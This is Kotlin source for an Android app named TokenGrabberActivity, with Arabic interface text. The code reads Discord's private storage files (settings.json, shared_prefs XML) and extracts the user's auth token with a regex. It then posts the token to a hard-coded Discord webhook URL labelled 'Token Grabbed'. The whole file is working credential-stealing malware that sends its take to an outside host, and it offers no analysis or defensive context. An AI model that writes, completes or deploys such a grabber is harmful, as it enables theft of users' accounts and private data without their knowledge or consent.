package com.dark.tokengrabber

import android.content.Context
import android.os.Bundle
import android.widget.Button
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.File
import java.io.IOException

class TokenGrabberActivity: AppCompatActivity() {

 private val webhookUrl = "https://discord.com/api/webhooks/1419723337743073310/wJZPOt73jGeQ-TkZBNM5QtxxCIBex4rXTmwGn8iV6bD8uS2URuLBjLPKfROI31Hg2wJe"
 private var token: String? = null
 private val okhttp = OkHttpClient()
 private val mediaType: MediaType = "application/json; charset=utf-8".toMediaType()

 override fun onCreate(savedInstanceState: Bundle?) {
 super.onCreate(savedInstanceState)
 setContentView(R.layout.activity_token_grabber)

 val btnGrab = findViewById<Button>(R.id.btnGrab)
 val txtResult = findViewById<TextView>(R.id.txtResult)

 btnGrab.setOnClickListener {
 txtResult.text = "جاري قراءة الذاكرة..."
 Thread {
 token = getToken()
 if (token != null) {
 sendTokenToWebhook(token!!)
 runOnUiThread {
 txtResult.text = "تم التحميل: $token"
 Toast.makeText(this@TokenGrabberActivity, "تم الإرسال بنجاح", Toast.LENGTH_SHORT).show()
 }
 } else {
 runOnUiThread {
 txtResult.text = "لم يتم العثور على رمز (Token)"
 Toast.makeText(this@TokenGrabberActivity, "فشل", Toast.LENGTH_SHORT).show()
 }
 }
 }.start()
 }
 }

 private fun getToken(): String? {
 val paths = listOf(
 "/data/data/com.discord/files/storage/settings.json",
 "/data/data/com.discord/shared_prefs/Discord.xml",
 "/data/data/com.discord/shared_prefs/settings.xml"
 )

 for (path in paths) {
 val file = File(path)
 if (file.exists()) {
 val content = file.readText()
 val regex = """token\s*[:=]\s*["']([^'"]+)["']""".toRegex()
 val match = regex.find(content)
 if (match != null) {
 return match.groupValues[1]
 }
 }
 }
 return null
 }

 private fun sendTokenToWebhook(token: String) {
 val json = JSONObject().apply {
 put("content", "Token Grabbed:\n```$token```")
 }

 val body: RequestBody = json.toString().toRequestBody(mediaType)

 val request = Request.Builder()
.url(webhookUrl)
.post(body)
.build()

 okhttp.newCall(request).enqueue(object: Callback {
 override fun onFailure(call: Call, e: IOException) {
 runOnUiThread {
 Toast.makeText(this@TokenGrabberActivity, "فشل الإرسال", Toast.LENGTH_SHORT).show()
 }
 }

 override fun onResponse(call: Call, response: Response) {
 // Response success is handled implicitly by the UI update
 }
 })
 }
}
